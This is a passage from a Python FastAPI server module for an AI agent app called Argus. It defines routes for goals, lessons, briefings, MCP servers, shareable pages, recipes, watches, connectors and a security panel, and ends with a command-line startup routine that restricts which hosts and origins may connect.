            goals.pause(gid)
        elif action == "resume":
            goals.resume(gid)
            team.kick()
        elif action == "cancel":
            goals.cancel(gid)
        elif action == "skip":
            goals.skip_step(gid, int(b.get("step") or 0))
            team.kick()
        elif action == "budget":
            goals.set_budget(gid, b.get("budget") or {})
        elif action == "deadline":
            goals.set_deadline(gid, b.get("deadline") or None)
        elif action == "replan":
            await asyncio.to_thread(goals.plan, gid)
            goals.tick()
            team.kick()
        elif action == "steps":
            goals.set_plan(gid, b.get("steps") or [])
            goals.tick()
            team.kick()
        else:
            return _err(ValueError("unknown action"), 404)
    except (goals.GoalError, ValueError) as e:
        return _err(e)
    return goals.view(gid)


@app.delete("/api/goals/{gid}")
def goals_delete(gid: int):
    from argus import goals

    try:
        goals.delete(gid)
    except goals.GoalError as e:
        return _err(e, 404)
    return {"ok": True}


@app.get("/api/goals/{gid}/deadline.ics")
def goals_ics(gid: int):
    from argus import goals

    try:
        ics = goals.deadline_ics(gid)
    except goals.GoalError as e:
        return _err(e, 404)
    return Response(ics, media_type="text/calendar",
                    headers={"Content-Disposition": f'attachment; filename="goal-{gid}-deadline.ics"'})


# --------------------------------------------------------------------------- learning from outcomes

@app.get("/api/learning")
def learning_get():
    from argus import learning

    return learning.overview()


@app.patch("/api/learning")
async def learning_set(request: Request):
    from argus import learning

    learning.save_settings(await request.json())
    return learning.overview()


@app.post("/api/learning/lessons")
async def learning_add(request: Request):
    from argus import learning

    b = await request.json()
    agent = str(b.get("agent") or "all")
    if agent != "all":
        try:
            team.get_agent(agent)
        except Exception:
            return _err(ValueError("no such teammate"))
    les = learning.add_lesson(agent, str(b.get("text") or ""), source="owner")
    if not les:
        return _err(ValueError("write the lesson first"))
    return learning.overview()


@app.post("/api/learning/distill/{agent}")
async def learning_distill(agent: str):
    from argus import learning

    added = await asyncio.to_thread(learning.distill, agent, True)
    return {**learning.overview(), "added": len(added)}


@app.patch("/api/learning/lessons/{lid}")
async def learning_edit(lid: int, request: Request):
    from argus import learning

    b = await request.json()
    try:
        learning.edit_lesson(lid, text=b.get("text"), active=b.get("active"))
    except ValueError as e:
        return _err(e, 404)
    return learning.overview()


@app.delete("/api/learning/lessons/{lid}")
def learning_delete(lid: int):
    from argus import learning

    learning.delete_lesson(lid)
    return learning.overview()


# --------------------------------------------------------------------------- semantic memory

@app.get("/api/recall")
async def recall_search(q: str = "", where: str = ""):
    from argus import vectors

    srcs = tuple(s for s in where.split(",") if s in vectors.SOURCES) or vectors.SOURCES
    hits = await asyncio.to_thread(vectors.search, q, 20, srcs) if q.strip() else []
    return {"status": vectors.status(), "hits": hits}


@app.post("/api/recall/sync")
async def recall_sync():
    from argus import vectors

    try:
        r = await asyncio.to_thread(vectors.sync, 2000)
    except Exception as e:
        return _err(e)
    return {"status": vectors.status(), "result": r}


# --------------------------------------------------------------------------- briefing

@app.get("/api/briefing")
def briefing_get():
    from argus import briefing

    return {"latest": briefing.latest(), "history": [{"date": b["date"], "kind": b["kind"], "created": b["created"]}
                                                      for b in briefing.history()],
            "settings": briefing.settings(), "calendar": briefing.calendar_ready()}


@app.post("/api/briefing")
async def briefing_build(request: Request):
    from argus import briefing

    b = await request.json() if (await request.body()) else {}
    kind = "weekly" if b.get("kind") == "weekly" else "daily"
    out = await asyncio.to_thread(briefing.build, kind)
    briefing.save(out)
    return briefing_get()


@app.get("/api/briefing/{day}/{kind}")
def briefing_one(day: str, kind: str):
    from argus import briefing

    b = next((x for x in briefing.history() if x["date"] == day and x["kind"] == kind), None)
    return b or _err(ValueError("no such briefing"), 404)


@app.patch("/api/briefing")
async def briefing_settings(request: Request):
    from argus import briefing

    try:
        briefing.save_settings(await request.json())
    except ValueError as e:
        return _err(e)
    return briefing_get()


@app.get("/api/briefing/prep")
async def briefing_prep(q: str = ""):
    from argus import briefing

    if not q.strip():
        return _err(ValueError("say which meeting"))
    return await asyncio.to_thread(briefing.prep, {"title": q[:200], "where": "", "time": "", "all_day": False})


# --------------------------------------------------------------------------- desktop apps

@app.get("/api/desktop")
async def desktop_get():
    from argus import desktopctl

    st = desktopctl.status()
    apps, error = [], ""
    if st["enabled"]:
        try:
            apps = await asyncio.to_thread(desktopctl.list_apps)
        except desktopctl.DesktopError as e:
            error = str(e)
    return {**st, "apps": apps, "error": error}


@app.patch("/api/desktop")
async def desktop_set(request: Request):
    from argus import desktopctl

    desktopctl.save_settings(await request.json())
    return await desktop_get()


@app.get("/api/desktop/read")
async def desktop_read(app_name: str = "", window: int = 0):
    from argus import desktopctl

    try:
        t = await asyncio.to_thread(desktopctl.read, app_name, window)
    except desktopctl.DesktopError as e:
        return _err(e)
    return t


# --------------------------------------------------------------------------- settings: data key, browser

@app.get("/api/security/key")
def key_storage():
    import sys

    return {"backend": st().key_backend, "platform": sys.platform}


@app.post("/api/security/key")
async def key_storage_set(request: Request):
    body = await request.json()
    try:
        await asyncio.to_thread(st().set_backend, str(body.get("backend") or ""))
    except Exception as e:
        return _err(e)
    security.AuditLog(st()).record("key_backend", backend=st().key_backend)
    return {"ok": True, "backend": st().key_backend}


BROWSER_CHANNELS = [("auto", "Best available (Chrome, then Edge, then built-in)"), ("chrome", "Google Chrome"),
                    ("msedge", "Microsoft Edge"), ("chromium", "Built-in Chromium")]


def _channel_installed(c: str) -> bool:
    import shutil
    import sys

    if c in ("auto", "chromium"):
        return True
    paths = {"darwin": {"chrome": ["/Applications/Google Chrome.app"], "msedge": ["/Applications/Microsoft Edge.app"]},
             "win32": {"chrome": [r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                                  r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe"],
                       "msedge": [r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"]}}
    if sys.platform in paths:
        return any(Path(p).exists() for p in paths[sys.platform][c])
    return bool(shutil.which({"chrome": "google-chrome", "msedge": "microsoft-edge"}[c]))


@app.get("/api/browser/settings")
def browser_settings():
    from ..bip import policy

    saved = st().get("browser_settings", {}) or {}
    bcfg = policy.cfg_of(CFG)
    return {"max_sessions": int(saved.get("max_sessions") or bcfg.get("max_sessions", 10)),
            "channel": saved.get("channel") or bcfg.get("engine") or "auto", "autonomous": bool(saved.get("autonomous")),
            "channels": [{"id": c, "label": l, "available": _channel_installed(c)} for c, l in BROWSER_CHANNELS]}


@app.patch("/api/browser/settings")
async def browser_settings_set(request: Request):
    body = await request.json()

    def upd(s):
        if "max_sessions" in body:
            s["max_sessions"] = max(1, min(30, int(body["max_sessions"] or 10)))
        if body.get("channel") in dict(BROWSER_CHANNELS):
            s["channel"] = body["channel"]
        if "autonomous" in body:
            s["autonomous"] = bool(body["autonomous"])
    try:
        st().update("browser_settings", upd, {})
    except (TypeError, ValueError) as e:
        return _err(e)
    return browser_settings()


# --------------------------------------------------------------------------- updates

@app.get("/api/update")
async def update_status(refresh: int = 0):
    """refresh=1: ask GitHub if the last check is over 12 hours old (the page does this on load), unless updates are off."""
    from argus import updater

    if refresh and updater.mode() != "off":
        await asyncio.to_thread(updater.check, False)
    out = updater.status()
    out["desktop"] = bool(STATE.get("desktop"))
    return out


@app.post("/api/update/check")
async def update_check():
    from argus import updater

    await asyncio.to_thread(updater.check, True)
    return await update_status()


@app.post("/api/update/install")
def update_install(request: Request):
    """Download, verify and install the new version, then restart. Only from this computer, in the desktop app."""
    from argus import updater

    if not _local_request(request):
        return _err(ValueError("Update Argus from the computer it runs on."), 403)
    if not STATE.get("desktop"):
        return _err(ValueError("Only the desktop app updates itself. Download the new version from the releases page."))
    why = updater.cannot_install()
    if why:
        return _err(ValueError(why))
    threading.Thread(target=updater.update_now, name="argus-update", daemon=True).start()
    out = updater.status()
    out["desktop"] = True
    return out


@app.patch("/api/update")
async def update_settings(request: Request):
    from argus import updater

    body = await request.json()
    try:
        if "mode" in body:
            updater.set_mode(str(body["mode"]))
        if body.get("skip"):
            updater.skip(str(body["skip"]))
        if body.get("seen"):
            updater.seen_update()
    except ValueError as e:
        return _err(e)
    return await update_status()


# --------------------------------------------------------------------------- connected apps (MCP servers)

def _mcp_list():
    from argus import mcpclient

    return {"servers": [mcpclient.public(x) for x in mcpclient.servers()]}


def _mcp_guard_local(request: Request, specs: list[dict]):
    """A local MCP server is a program Argus starts on this computer: only set one up from this computer, never
    from a remote session (a stolen sign-in must not be able to run programs)."""
    if any(x.get("command") for x in specs) and not _local_request(request):
        return _err(ValueError("Local servers run a program on this computer, so add or change them in Argus on this "
                               "computer. Remote servers (an https URL) can be added from anywhere."), 403)
    return None


@app.get("/api/mcp")
def mcp_list():
    return _mcp_list()


@app.post("/api/mcp")
async def mcp_add(request: Request):
    """Add servers from a form ({name, command, args, env} or {name, url, headers}) or a pasted JSON snippet
    ({"config": "{\"mcpServers\": ...}"}). Each new server is connected once to read its tools."""
    from argus import mcpclient

    body = await request.json()
    try:
        specs = mcpclient.parse_config(body["config"]) if body.get("config") else [body]
        for x in specs:
            x.setdefault("mode", body.get("mode") or "ask")
        bad = _mcp_guard_local(request, specs)
        if bad:
            return bad
        saved = [mcpclient.save_server(x, replace=body.get("replace")) for x in specs]
    except (KeyError, TypeError, ValueError) as e:
        return _err(e)
    for x in saved:
        await asyncio.to_thread(mcpclient.refresh, x["name"])
    out = _mcp_list()
    out["added"] = [x["name"] for x in saved]
    return out


@app.patch("/api/mcp/{name}")
async def mcp_update(name: str, request: Request):
    from argus import mcpclient

    body = await request.json()
    try:
        mcpclient.update_server(name, **{k: body[k] for k in ("enabled", "mode", "disabled_tools") if k in body})
    except (TypeError, ValueError) as e:
        return _err(e)
    return _mcp_list()


@app.post("/api/mcp/{name}/refresh")
async def mcp_refresh(name: str):
    from argus import mcpclient

    try:
        await asyncio.to_thread(mcpclient.close, name)
        await asyncio.to_thread(mcpclient.refresh, name)
    except ValueError as e:
        return _err(e, 404)
    return _mcp_list()


@app.delete("/api/mcp/{name}")
async def mcp_remove(name: str):
    from argus import mcpclient

    ok = await asyncio.to_thread(mcpclient.remove_server, name)
    return _mcp_list() if ok else _err(ValueError(f"No server called {name}"), 404)


@app.get("/api/mcp/directory")
async def mcp_directory(q: str = "", cursor: str = ""):
    """Search the official MCP Registry. Each result comes with a ready-to-fill Add form; nothing is installed."""
    from argus import mcpdirectory

    try:
        return await asyncio.to_thread(mcpdirectory.search, q, cursor)
    except ValueError as e:
        return _err(e, 502)


@app.post("/api/mcp/{name}/signin")
async def mcp_signin(name: str):
    """Start signing in to a remote app. Returns {url}: the app's own sign-in page, which sends you back to
    /api/oauth/mcp/callback. Or {done} if no sign-in page was needed."""
    from argus import mcpclient

    mcpclient.REDIRECT_BASE = STATE["base"]
    try:
        out = await asyncio.to_thread(mcpclient.start_sign_in, name, oauth_redirect("mcp"))
    except ValueError as e:
        return _err(e)
    return {**out, **_mcp_list()}


@app.post("/api/mcp/{name}/signout")
async def mcp_signout(name: str):
    from argus import mcpclient

    try:
        await asyncio.to_thread(mcpclient.sign_out, name)
    except ValueError as e:
        return _err(e, 404)
    return _mcp_list()


@app.get("/api/mcp/{name}/log")
def mcp_log(name: str):
    from argus import mcpclient

    if not mcpclient.get_server(name):
        return _err(ValueError(f"No server called {name}"), 404)
    p = mcpclient._log_path(name)
    text = p.read_text(errors="replace")[-8000:] if p.exists() else ""
    return {"log": security.redact(text) or "(nothing logged yet)"}


# --------------------------------------------------------------------------- drive

@app.get("/api/drive")
async def drive_list(q: str = "", kind: str = "all", by: str = "project"):
    from argus import drive

    return await asyncio.to_thread(drive.grouped, q[:200], kind if kind in ("all", "reports", "files", "uploads") else "all",
                                   by if by in ("project", "goal", "agent", "type", "none") else "project")


@app.get("/api/drive/upload/{name}")
def drive_upload_file(name: str):
    from argus import drive

    p = drive.upload_path(name)
    if not p:
        return JSONResponse({"error": "not found"}, status_code=404)
    resp = FileResponse(p, filename=p.name.split("-", 1)[-1], content_disposition_type="attachment")
    resp.headers["Content-Security-Policy"] = "sandbox; default-src 'none'"
    return resp


@app.post("/api/drive")
async def drive_add(file: UploadFile = File(...)):
    from argus import drive

    data = await file.read(drive.MAX_UPLOAD + 1)
    try:
        return drive.add_file(file.filename or "file", data)
    except (ValueError, security.SecurityError) as e:
        return _err(e)


@app.get("/api/router")
async def router_get():
    from argus import router

    return await asyncio.to_thread(router.overview)


@app.patch("/api/router")
async def router_set(request: Request):
    from argus import router

    try:
        router.save_settings(await request.json())
    except ValueError as e:
        return _err(e)
    return await asyncio.to_thread(router.overview)


# --------------------------------------------------------------------------- shareable pages

PAGE_CSP = ("sandbox; default-src 'none'; style-src 'unsafe-inline'; img-src data:; base-uri 'none'; form-action 'none'; "
            "frame-ancestors 'none'")


@app.get("/p/{token}")
def page_public(token: str):
    """A shared page. No sign-in: the unguessable link is the key. Off or unknown links look the same (404)."""
    from argus import pages

    p = pages.by_token(token)
    doc = pages.html_of(p["id"]) if p else ""
    if not doc:
        return HTMLResponse("<!doctype html><meta charset=utf-8><title>Not found</title><p>This page doesn't exist or was "
                            "turned off.", status_code=404, headers={"Content-Security-Policy": PAGE_CSP})
    return HTMLResponse(doc, headers={"Content-Security-Policy": PAGE_CSP, "X-Robots-Tag": "noindex, nofollow",
                                      "Referrer-Policy": "no-referrer", "Cache-Control": "no-cache"})


def _page_view(p: dict) -> dict:
    out = {k: v for k, v in p.items() if k != "token"}
    out["url"] = f"{STATE['base']}/p/{p['token']}"
    return out


def _pages_list():
    from argus import pages

    return {"pages": [_page_view(p) for p in sorted(pages.pages(), key=lambda x: x.get("updated", ""), reverse=True)],
            "public": bool(STATE["secure"])}


@app.get("/api/pages")
def pages_list():
    return _pages_list()


@app.post("/api/pages")
async def pages_publish(request: Request):
    """Make a page from a report ({run_id}) or from text you give ({title, text})."""
    from argus import pages, reports

    body = await request.json()
    try:
        if body.get("run_id"):
            r = reports.get(str(body["run_id"]))
            if not r:
                raise pages.PageError("No such report.")
            title = str(body.get("title") or "").strip() or ((r.get("report") or "").strip().splitlines() or ["Report"])[0].lstrip("# ")[:120]
            p = pages.for_ref("run", r["id"]) or pages.publish(title, r.get("report") or "", kind="run", ref=r["id"],
                                                                subtitle=(r.get("finished") or "")[:16].replace("T", " "),
                                                                note="Parts of this report come from outside sources." if r.get("tainted") else "")
        else:
            p = pages.publish(str(body.get("title") or "Report"), str(body.get("text") or ""))
    except pages.PageError as e:
        return _err(e)
    return {**_pages_list(), "page": _page_view(p)}


@app.patch("/api/pages/{pid}")
async def pages_edit(pid: str, request: Request):
    from argus import pages

    body = await request.json()
    try:
        if "enabled" in body:
            pages.set_enabled(pid, bool(body["enabled"]))
        if body.get("new_link"):
            pages.new_link(pid)
    except pages.PageError as e:
        return _err(e, 404)
    return _pages_list()


@app.delete("/api/pages/{pid}")
def pages_delete(pid: str):
    from argus import pages

    try:
        pages.delete(pid)
    except pages.PageError as e:
        return _err(e, 404)
    return _pages_list()


@app.get("/api/pages/{pid}/download")
def pages_download(pid: str):
    from argus import pages

    try:
        p = pages.get(pid)
    except pages.PageError as e:
        return _err(e, 404)
    name = re.sub(r"[^A-Za-z0-9._-]+", "-", p["title"]).strip("-")[:60] or "page"
    return Response(pages.html_of(pid), media_type="text/html; charset=utf-8",
                    headers={"Content-Disposition": f'attachment; filename="{name}.html"'})


# --------------------------------------------------------------------------- recipes (saved multi-step automations)

def _recipe_view(r: dict) -> dict:
    from argus import team

    out = {k: v for k, v in r.items() if k != "last_slot"}
    try:
        nxt = team.next_run(r["schedule"]) if r.get("enabled", True) else None
    except ValueError:
        nxt = None
    out["next"] = nxt.isoformat(timespec="minutes") if nxt else None
    if r.get("page"):
        from argus import pages

        try:
            out["page"] = _page_view(pages.get(r["page"]))
        except pages.PageError:
            out["page"] = None
    return out


def _recipes_list():
    from argus import recipes, team

    return {"recipes": [_recipe_view(r) for r in recipes.recipes()],
            "teammates": [{"id": a["id"], "title": a["title"], "icon": a.get("icon")} for a in team.roster()],
            "daemon": team.status().get("running", False)}


@app.get("/api/recipes")
def recipes_list():
    return _recipes_list()


@app.post("/api/recipes/draft")
async def recipes_draft(request: Request):
    from argus import recipes

    body = await request.json()
    try:
        return await asyncio.to_thread(recipes.draft, str(body.get("text") or ""))
    except recipes.RecipeError as e:
        return _err(e)


@app.post("/api/recipes")
async def recipes_create(request: Request):
    from argus import recipes

    body = await request.json()
    try:
        r = recipes.create(body)
        if body.get("run_now"):
            r = recipes.start(r["id"])
    except recipes.RecipeError as e:
        return _err(e)
    return {**_recipes_list(), "recipe": _recipe_view(r)}


@app.patch("/api/recipes/{rid}")
async def recipes_edit(rid: int, request: Request):
    from argus import recipes

    try:
        recipes.edit(rid, await request.json())
    except recipes.RecipeError as e:
        return _err(e)
    return _recipes_list()


@app.delete("/api/recipes/{rid}")
def recipes_delete(rid: int):
    from argus import recipes

    try:
        recipes.delete(rid)
    except recipes.RecipeError as e:
        return _err(e, 404)
    return _recipes_list()


@app.post("/api/recipes/{rid}/run")
def recipes_run(rid: int):
    from argus import recipes

    try:
        recipes.start(rid)
    except recipes.RecipeError as e:
        return _err(e)
    return _recipes_list()


@app.post("/api/recipes/{rid}/page")
def recipes_page(rid: int):
    """Put the latest result on the recipe's page now (and keep updating it after each run)."""
    from argus import pages, recipes

    try:
        r = recipes.get(rid)
        last = next((x for x in r.get("runs") or [] if x.get("status") == "ok"), None)
        if not last:
            raise recipes.RecipeError("Run the recipe once first: the page shows its latest result.")
        p = pages.publish_recipe_run(r, last)
        recipes.edit(rid, {"deliver": {**(r.get("deliver") or {}), "page": True}})
        recipes._update(rid, lambda x: x.update(page=p["id"]))
    except (recipes.RecipeError, pages.PageError) as e:
        return _err(e)
    return _recipes_list()


@app.post("/api/recipes/{rid}/stop")
def recipes_stop(rid: int):
    from argus import recipes

    try:
        recipes.stop(rid)
    except recipes.RecipeError as e:
        return _err(e, 404)
    return _recipes_list()


@app.get("/api/watches")
def watches_list():
    from argus import watches

    return {"watches": watches.watches(), "alerts": watches.alerts(limit=150), "unread": watches.unread(),
            "kinds": watches.KINDS}


@app.post("/api/watches")
async def watches_create(request: Request):
    from argus import watches

    b = await request.json()
    try:
        w = await asyncio.to_thread(watches.create, str(b.get("text") or ""), kind=str(b.get("kind") or ""),
                                    target=str(b.get("target") or ""), every=int(b.get("every") or 0),
                                    threshold=int(b.get("threshold") or watches.DEFAULT_THRESHOLD))
    except (watches.WatchError, ValueError) as e:
        return _err(e)
    return w


@app.patch("/api/watches/{wid}")
async def watches_edit(wid: int, request: Request):
    from argus import watches

    try:
        return watches.edit(wid, await request.json())
    except (watches.WatchError, ValueError) as e:
        return _err(e)


@app.post("/api/watches/{wid}/check")
async def watches_check(wid: int):
    from argus import watches

    try:
        out = await asyncio.to_thread(watches.check, wid)
    except watches.WatchError as e:
        return _err(e, 404)
    return {"alerts": out, "watch": watches.get(wid)}


@app.delete("/api/watches/{wid}")
def watches_delete(wid: int):
    from argus import watches

    watches.delete(wid)
    return {"ok": True}


@app.post("/api/alerts/{aid}/{action}")
async def alerts_action(aid: int, action: str):
    from argus import watches

    try:
        if action == "goal":
            g = await asyncio.to_thread(watches.alert_to_goal, aid)
            return {"goal": g["id"]}
        if action in ("seen", "dismissed", "new"):
            return watches.set_alert(aid, action)
    except (watches.WatchError, ValueError) as e:
        return _err(e)
    return _err(ValueError("unknown action"), 404)


@app.get("/api/evidence")
def evidence_get(subject: str = "", report: str = ""):
    from argus import evidence

    if subject:
        return {"claims": evidence.for_subject(subject[:200]), "stats": evidence.stats()}
    if report:
        return {"claims": evidence.for_report(report[:40]), "stats": evidence.stats()}
    return {"conflicts": evidence.conflicts(), "stats": evidence.stats()}


@app.post("/api/evidence/check")
async def evidence_check(request: Request):
    from argus import evidence

    b = await request.json()
    return {"results": await asyncio.to_thread(evidence.check, str(b.get("text") or "")[:12000])}


@app.post("/api/evidence/claim")
async def evidence_add(request: Request):
    from argus import evidence, graph

    b = await request.json()
    try:
        return evidence.add(str(b.get("subject") or ""), str(b.get("attribute") or ""), str(b.get("value") or ""),
                            graph.source("you", "page", "You added this", str(b.get("value") or "")[:200], "owner"))
    except ValueError as e:
        return _err(e)


@app.post("/api/evidence/claim/{cid}")
async def evidence_verify(cid: int, request: Request):
    from argus import evidence

    b = await request.json()
    try:
        return evidence.verify(cid, str(b.get("verdict") or ""))
    except ValueError as e:
        return _err(e)


@app.post("/api/evidence/report/{run_id}")
async def evidence_report(run_id: str):
    """Show the evidence for a report: extract its claims now if that hasn't happened yet."""
    from argus import evidence, graph

    found = evidence.for_report(run_id[:40])
    if not found:
        r = reports.get(run_id[:40])
        if not r:
            return _err(ValueError("no such report"), 404)
        await asyncio.to_thread(evidence.learn, r.get("report") or "",
                                graph.source("report", f"report:{r['id']}", f"Report by {r['agent']}", (r.get("report") or "")[:200], r["agent"]))
        found = evidence.for_report(run_id[:40])
    return {"claims": found}


@app.get("/api/factory")
def factory_list():
    from argus import skillfactory

    return {"drafts": skillfactory.drafts(), "suggestions": skillfactory.suggestions()}


@app.post("/api/factory")
async def factory_create(request: Request):
    from argus import skillfactory

    b = await request.json()
    try:
        if b.get("run"):
            d = await asyncio.to_thread(skillfactory.from_run, str(b["run"])[:40])
        elif b.get("recording"):
            d = await asyncio.to_thread(skillfactory.from_recording, str(b["recording"])[:60])
        elif b.get("improve"):
            d = await asyncio.to_thread(skillfactory.improve, str(b["improve"])[:64], str(b.get("feedback") or "")[:3000])
        else:
            d = await asyncio.to_thread(skillfactory.from_text, str(b.get("text") or ""), str(b.get("examples") or "")[:4000],
                                        str(b.get("name") or ""))
    except (skillfactory.FactoryError, ValueError) as e:
        return _err(e)
    except Exception as e:
        return _err(RuntimeError(f"{type(e).__name__}: {e}"))
    return d


@app.post("/api/factory/{did}/{action}")
async def factory_action(did: int, action: str, request: Request):
    from argus import skillfactory

    b = await request.json() if (await request.body()) else {}
    try:
        if action == "test":
            return await asyncio.to_thread(skillfactory.test, did)
        if action == "submit":
            return {"outbox": skillfactory.submit(did)}
        if action == "edit":
            return await asyncio.to_thread(skillfactory.edit, did, str(b.get("path") or ""), str(b.get("text") or ""))
    except (skillfactory.FactoryError, business.BusinessError, ValueError) as e:
        return _err(e)
    return _err(ValueError("unknown action"), 404)


@app.delete("/api/factory/{did}")
def factory_delete(did: int):
    from argus import skillfactory

    skillfactory.delete(did)
    return {"ok": True}


@app.get("/api/company")
def company_get():
    return {"company": business.company(), "fields": business.COMPANY_FIELDS, "mail": business.mail_public()}


@app.post("/api/company")
async def company_set(request: Request):
    try:
        return business.set_company(await request.json())
    except business.BusinessError as e:
        return _bad(e)


@app.post("/api/mail")
async def mail_set(request: Request):
    try:
        return business.set_mail(await request.json())
    except business.BusinessError as e:
        return _bad(e)


@app.post("/api/mail/test")
async def mail_test():
    return await asyncio.to_thread(business.test_mail)


@app.get("/api/connectors")
def connectors_get():
    return connectors.public()


@app.post("/api/connectors/{name}")
async def connectors_set(name: str, request: Request):
    try:
        return connectors.save(name, await request.json())
    except business.BusinessError as e:
        return _bad(e)


@app.post("/api/connectors/{name}/test")
async def connectors_test(name: str):
    if name not in connectors.SPEC:
        return _bad(ValueError("unknown connector"), 404)
    return await asyncio.to_thread(connectors.test, name)


@app.delete("/api/connectors/{name}")
def connectors_delete(name: str):
    if name not in connectors.SPEC:
        return _bad(ValueError("unknown connector"), 404)
    connectors.remove(name)
    return {"ok": True}


@app.get("/api/oauth/{name}/start")
def oauth_start(name: str):
    if name != "reddit":
        return _bad(ValueError("unknown sign-in"), 404)
    try:
        return RedirectResponse(social.reddit_auth_url(oauth_redirect(name)), status_code=303)
    except business.BusinessError as e:
        return RedirectResponse(f"/#team?connect=reddit&error={urllib_quote(str(e))}", status_code=303)


@app.get("/api/oauth/{name}/callback")
async def oauth_callback(name: str, code: str = "", state: str = "", error: str = "", iss: str = ""):
    if name == "mcp":
        return await _mcp_callback(code, state, error, iss)
    if name != "reddit":
        return _bad(ValueError("unknown sign-in"), 404)
    return await asyncio.to_thread(_reddit_callback, code, state, error)


async def _mcp_callback(code: str, state: str, error: str, iss: str):
    from argus import mcpclient

    try:
        server = mcpclient.finish_sign_in(state, code, iss, error)
    except ValueError as e:
        return _back(f"/#settings?mcp=&error={urllib_quote(str(e)[:200])}")
    view = await asyncio.to_thread(mcpclient.wait_sign_in, server, 90)
    if view.get("error") or not view.get("signed_in"):
        msg = view.get("error") or "The sign-in didn't finish."
        return _back(f"/#settings?mcp={urllib_quote(server)}&error={urllib_quote(msg[:200])}")
    return _back(f"/#settings?mcp={urllib_quote(server)}&ok={len(view.get('tools') or [])}")


def _reddit_callback(code: str, state: str, error: str):
    name = "reddit"
    try:
        if error:
            raise business.BusinessError(f"Reddit said: {error}")
        who = social.reddit_finish(code, state, oauth_redirect(name))
        connectors.test("reddit")
        return _back(f"/#team?connect=reddit&ok={urllib_quote(who)}")
    except business.BusinessError as e:
        return _back(f"/#team?connect=reddit&error={urllib_quote(str(e)[:200])}")


def _back(url: str) -> HTMLResponse:
    """Return to the app with a same-site navigation (a redirect would still count as cross-site, so the browser
    would hold back the session cookie and show the sign-in page)."""
    import html as _html

    u = _html.escape(url, quote=True)
    return HTMLResponse(f'<!doctype html><meta charset="utf-8"><meta http-equiv="refresh" content="0;url={u}">'
                        f'<title>Argus</title><p>Signed in. <a href="{u}">Back to Argus</a></p>')


def oauth_redirect(name: str) -> str:
    return f"{STATE['base']}/api/oauth/{name}/callback"


def urllib_quote(s: str) -> str:
    import urllib.parse

    return urllib.parse.quote(s or "", safe="")


@app.get("/api/connectors/{name}/redirect")
def connectors_redirect(name: str):
    return {"redirect_uri": oauth_redirect(name)}


# --------------------------------------------------------------------------- security panel

@app.get("/api/security")
def security_status():
    log = security.AuditLog(st())
    ok, detail = log.verify()
    entries = [e for e in log.entries() if e.get("event") in ("tool", "mcp_tool")][-40:]  # outbox decisions are in the Approvals view
    policy = {**security.DEFAULT_POLICY, **(CFG.get("policy") or {})}
    return {
        "sandbox": sandbox.pick_backend(CFG), "docker_context": (sandbox.docker_base(CFG)[2:] or [None])[0],
        "key_backend": st().key_backend, "audit_ok": ok, "audit_detail": detail, "policy": policy,
        "taint_escalation": CFG.get("taint_escalation", True),
        "recent": [{"ts": e["ts"], "tool": e.get("tool", e["event"]), "decision": e.get("decision"),
                    "approved": e.get("approved"), "tainted": e.get("tainted"), "reason": e.get("reason", "")}
                   for e in reversed(entries)],
    }


# --------------------------------------------------------------------------- main

def main() -> None:
    import argparse
    import sys

    runtime.utf8_console()
    ap = argparse.ArgumentParser(prog="argus-web")
    ap.add_argument("--port", type=int, default=7860)
    ap.add_argument("--show-password", action="store_true", help="print the web password and exit")
    ap.add_argument("--set-password", action="store_true", help="choose your web password here in the terminal, then exit")
    ap.add_argument("--no-browser", action="store_true")
    ap.add_argument("--public-url", default=os.environ.get("ARGUS_PUBLIC_URL", ""),
                    help="the https:// address you reach Argus at through a tunnel or reverse proxy (Tailscale, Caddy, "
                         "Cloudflare Tunnel). Only that host is accepted, and cookies become Secure.")
    ap.add_argument("--host", default="127.0.0.1",
                    help="address to listen on. Keep 127.0.0.1 behind a proxy; anything else needs --public-url")
    a = ap.parse_args()
    if a.show_password:
        print(st().secret("web_password"))
        return
    if a.set_password:
        import getpass

        new = getpass.getpass(f"New Argus password ({MIN_PASSWORD}+ characters): ")
        if new != getpass.getpass("Type it again: "):
            sys.exit("argus-web: the two passwords don't match. Nothing changed.")
        err = save_password(new)
        if err:
            sys.exit(f"argus-web: {err}")
        st().put("web_sessions", {})
        print("✓ Password saved. Browsers that were signed in need to sign in again.")
        return
    try:
        configure_access(a.port, a.public_url, a.host)
    except ValueError as e:
        sys.exit(f"argus-web: {e}")
    if a.public_url:  # service logs on a server can be read by others: no sign-in links in them
        link = ""
        print(f"\n  👁  Argus is running at {STATE['base']} (listening on {a.host}:{a.port})\n\n"
              f"  Sign in with your password. Show it with: argus-web --show-password\n", flush=True)
    else:
        link = magic_link(a.port)
        first = "" if password_chosen() else "  First time? Open the link and Argus asks you to choose your password.\n"
        print(f"\n  👁  Argus is running at {STATE['base']}\n\n  One-click sign-in (valid 10 min, single use):\n  {link}\n\n{first}"
              f"  Or use the password: argus-web --show-password (choose your own: argus-web --set-password)\n", flush=True)
    if not a.no_browser and not a.public_url:
        threading.Timer(1.2, lambda: runtime.open_browser(link)).start()
    agentskills.ensure_installed()  # first run: Anthropic's open-source skills, pinned (in the background)
    uvicorn.run(app, host=a.host, port=a.port, server_header=False, log_level="warning")


def configure_access(port: int, public_url: str = "", host: str = "127.0.0.1") -> None:
    """Who may talk to this server. Local by default; with a public URL, also exactly that https origin."""
    import urllib.parse

    STATE["hosts"] = {f"127.0.0.1:{port}", f"localhost:{port}"}
    STATE["origins"] = {f"http://127.0.0.1:{port}", f"http://localhost:{port}"}
    STATE["base"], STATE["secure"] = f"http://127.0.0.1:{port}", False
    if public_url:
        u = urllib.parse.urlsplit(public_url.strip().rstrip("/"))
        if u.scheme != "https" or not u.hostname or u.path or u.query or u.username:
            raise ValueError("--public-url must be a plain https:// origin, e.g. https://argus.your-tailnet.ts.net")
        netloc = u.netloc.lower()
        STATE["hosts"] = {netloc} | ({f"{u.hostname}:443"} if not u.port else set())
        STATE["origins"] = {f"https://{netloc}"}
        STATE["base"], STATE["secure"] = f"https://{netloc}", True
    elif host not in ("127.0.0.1", "localhost", "::1"):
        raise ValueError("listening beyond this machine needs --public-url (and HTTPS in front); see docs/REMOTE.md")


if __name__ == "__main__":
    main()
